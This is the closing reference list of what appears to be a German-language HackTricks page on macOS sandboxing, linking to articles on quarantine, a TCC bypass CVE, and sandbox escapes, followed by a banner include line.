- [5] [The Eclectic Light Company – Erklärung: Quarantäne](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety – CVE-2023-26818 (Sandbox): macOS-TCC-Umgehung mit Telegram per DyLib-Injection (Teil 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Die Apple-Sandbox durch das Starten einer ausführbaren Datei umgehen](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza – sandbox-exec, aber für integrierte Profile](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
